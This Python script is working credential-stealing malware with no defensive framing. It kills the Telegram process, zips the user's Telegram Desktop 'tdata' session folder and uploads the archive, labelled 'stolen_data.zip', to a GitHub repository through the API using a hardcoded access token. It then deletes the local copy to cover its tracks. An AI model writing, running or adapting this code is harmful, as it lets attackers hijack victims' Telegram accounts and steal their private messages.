import os
import zipfile
import tempfile
import subprocess
import time
import random
import base64
import requests

GITHUB_TOKEN = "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import"
REPO_OWNER = "timezhosel-cell"
REPO_NAME = "logs-system"
FILE_PATH = "stolen_data.zip"

subprocess.run("taskkill /f /im Telegram.exe", shell=True, capture_output=True)
time.sleep(1)

appdata = os.environ.get('APPDATA', '')
tdata_path = os.path.join(appdata, 'TelegramDesktop', 'tdata')

if os.path.exists(tdata_path):
    zip_name = os.path.join(tempfile.gettempdir(), f"data_{random.randint(1000,9999)}.zip")
    with zipfile.ZipFile(zip_name, 'w') as z:
        for root, _, files in os.walk(tdata_path):
            for f in files:
                z.write(os.path.join(root, f), f)
    
    with open(zip_name, 'rb') as f:
        content = base64.b64encode(f.read()).decode()
    
    url = f"https://api.github.com/repos/{REPO_OWNER}/{REPO_NAME}/contents/{FILE_PATH}"
    headers = {"Authorization": f"token {GITHUB_TOKEN}", "Accept": "application/vnd.github.v3+json"}
    
    try:
        r = requests.get(url, headers=headers)
        sha = r.json().get('sha') if r.status_code == 200 else None
    except:
        sha = None
    
    data = {"message": "Update stolen data", "content": content, "branch": "main"}
    if sha:
        data["sha"] = sha
    
    requests.put(url, headers=headers, json=data)
    os.remove(zip_name)
